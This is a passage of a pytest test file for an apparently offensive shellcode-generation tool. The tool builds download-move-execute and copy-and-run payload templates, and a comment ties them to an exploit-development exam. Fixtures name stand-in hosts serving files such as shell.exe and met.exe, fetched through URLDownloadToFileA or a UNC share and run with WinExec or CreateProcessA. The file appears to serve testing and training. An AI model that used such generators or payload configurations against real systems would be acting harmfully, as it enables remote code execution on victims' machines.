        w = build_url_download_move_exec_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_url_download_move_exec_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "move_phase" in names
        assert "run_payload" in names
        assert "success" in names
        assert "fail" in names

    def test_workflow_with_custom_params(self):
        from emitrion.workflow.validator import validate
        w = build_url_download_move_exec_workflow(
            url="http://10.0.0.1/shell.exe",
            staging_path=r"C:\Users\Public\shell.exe",
            dst_path=r"C:\Windows\Temp\shell.exe",
        )
        result = validate(w)
        assert result.valid, result.errors


class TestUrlDownloadMoveExecTemplate:
    def test_probe_slots_finds_apis(self):
        tmpl = IRUrlDownloadMoveExecTemplate()
        config = TemplateConfig(
            url="http://10.0.0.1/p.exe",
            src_path=r"C:\Users\Public\p.exe",
            dst_path=r"C:\Temp\p.exe",
        )
        slots = tmpl.probe_slots(config)
        assert "URLDownloadToFileA" in slots
        assert "LoadLibraryA" in slots
        assert "MoveFileA" in slots
        assert "WinExec" in slots

    def test_probe_slots_finds_strings(self):
        tmpl = IRUrlDownloadMoveExecTemplate()
        config = TemplateConfig(
            url="http://10.0.0.1/p.exe",
            src_path=r"C:\Users\Public\p.exe",
            dst_path=r"C:\Temp\p.exe",
        )
        slots = tmpl.probe_slots(config)
        assert "urlmon_dll" in slots
        assert "url" in slots
        assert "staging_path" in slots
        assert "dst_path" in slots

    def test_cheatsheet(self):
        tmpl = IRUrlDownloadMoveExecTemplate()
        config = TemplateConfig(
            url="http://10.0.0.1/p.exe",
            src_path=r"C:\Public\p.exe",
            dst_path=r"C:\Temp\p.exe",
        )
        sheet = tmpl.cheatsheet(config)
        labels = [s[0] for s in sheet]
        assert "Download URL" in labels
        assert "Staging path (URLDownloadToFileA)" in labels
        assert "Final path (MoveFileA + WinExec)" in labels


class TestUrlDownloadMoveExecLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/met.exe",
            src_path=r"C:\Users\Public\met.exe",
            dst_path=r"C:\Windows\Temp\met.exe",
        )
        result = build(
            str(manifest_dir / "url_download_move_exec.yaml"),
            template_name="ir_url_download_move_exec",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_contains_workflow_labels(self, lowered_asm):
        assert "wf_entry:" in lowered_asm
        assert "wf_move_phase:" in lowered_asm
        assert "wf_run_payload:" in lowered_asm

    def test_contains_url_download_call(self, lowered_asm):
        assert "URLDownloadToFileA" in lowered_asm

    def test_contains_movefile(self, lowered_asm):
        assert "MoveFileA" in lowered_asm

    def test_contains_loadlibrary(self, lowered_asm):
        assert "LoadLibraryA" in lowered_asm

    def test_contains_winexec(self, lowered_asm):
        assert "WinExec" in lowered_asm


class TestUrlDownloadMoveExecEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            url="http://192.168.1.10/met.exe",
            src_path=r"C:\Users\Public\met.exe",
            dst_path=r"C:\Windows\Temp\met.exe",
        )
        result = build(
            str(manifest_dir / "url_download_move_exec.yaml"),
            template_name="ir_url_download_move_exec",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "URLDownloadToFileA" in result.contract_md
        assert "MoveFileA" in result.contract_md
        assert "WinExec" in result.contract_md


# ---------------------------------------------------------------------------
# CopyFileExA + CreateProcessA with dynamic user path (OSED exam pattern)
# ---------------------------------------------------------------------------


class TestCopyUserprofileExecWorkflow:
    def test_workflow_is_valid(self):
        from emitrion.workflow.validator import validate
        w = build_copy_userprofile_exec_workflow()
        result = validate(w)
        assert result.valid, result.errors

    def test_workflow_has_expected_blocks(self):
        w = build_copy_userprofile_exec_workflow()
        names = {b.name for b in w.blocks}
        assert "entry" in names
        assert "build_path" in names
        assert "use_path" in names
        assert "run_payload" in names
        assert "success" in names
        assert "fail" in names

    def test_default_exit_is_terminate_process(self):
        w = build_copy_userprofile_exec_workflow()
        success = [b for b in w.blocks if b.name == "success"][0]
        api_calls = [op for op in success.operations
                     if hasattr(op, "api_name")]
        assert any(c.api_name == "TerminateProcess" for c in api_calls)

    def test_custom_src_path(self):
        from emitrion.workflow.ir import ConstructString
        w = build_copy_userprofile_exec_workflow(
            src_path=r"\\10.0.0.1\tools\shell.exe",
        )
        strings = [op for b in w.blocks for op in b.operations
                   if isinstance(op, ConstructString)]
        src = [s for s in strings if s.name == "src_path"]
        assert len(src) == 1
        assert src[0].value == r"\\10.0.0.1\tools\shell.exe"


class TestCopyUserprofileExecTemplate:
    def test_probe_slots_finds_key_apis(self):
        tmpl = IRCopyUserprofileExecTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "GetUserNameA" in slots
        assert "CopyFileExA" in slots
        assert "CreateProcessA" in slots
        assert "TerminateProcess" in slots
        assert "lstrcatA" in slots
        assert "lstrcpyA" in slots
        assert "LoadLibraryA" in slots

    def test_probe_slots_finds_structs(self):
        tmpl = IRCopyUserprofileExecTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "si" in slots
        assert "pi" in slots

    def test_cheatsheet_shows_createprocessa(self):
        tmpl = IRCopyUserprofileExecTemplate()
        config = TemplateConfig()
        sheet = tmpl.cheatsheet(config)
        labels = [label for label, _ in sheet]
        assert any("CreateProcessA" in l for l in labels)

    def test_default_uses_terminate_process(self):
        tmpl = IRCopyUserprofileExecTemplate()
        config = TemplateConfig()
        slots = tmpl.probe_slots(config)
        assert "TerminateProcess" in slots
        assert "ExitProcess" not in slots


class TestCopyUserprofileExecLowering:
    @pytest.fixture
    def lowered_asm(self, manifest_dir):
        from emitrion.build import build
        config = TemplateConfig(
            src_path=r"\\192.168.1.10\share\met.exe",
        )
        result = build(
            str(manifest_dir / "copy_userprofile_exec.yaml"),
            template_name="ir_copy_userprofile_exec",
            config=config,
            out_dir="/dev/null",
            assemble=False,
        )
        return result.asm

    def test_lowered_asm_contains_key_apis(self, lowered_asm):
        assert "GetUserNameA" in lowered_asm
        assert "CopyFileExA" in lowered_asm
        assert "CreateProcessA" in lowered_asm
        assert "TerminateProcess" in lowered_asm
        assert "STARTUPINFOA" in lowered_asm

    def test_lowered_asm_contains_advapi32(self, lowered_asm):
        assert "advapi32" in lowered_asm


class TestCopyUserprofileExecEndToEnd:
    def test_build_produces_assembly(self, manifest_dir, tmp_path):
        from emitrion.build import build
        config = TemplateConfig(
            src_path=r"\\192.168.1.10\share\met.exe",
        )
        result = build(
            str(manifest_dir / "copy_userprofile_exec.yaml"),
            template_name="ir_copy_userprofile_exec",
            config=config,
            out_dir=str(tmp_path),
            assemble=False,
        )
        assert result.asm
        assert "main:" in result.asm
        assert result.contract_md
        assert "CopyFileExA" in result.contract_md
        assert "CreateProcessA" in result.contract_md
        assert "GetUserNameA" in result.contract_md
        assert "TerminateProcess" in result.contract_md
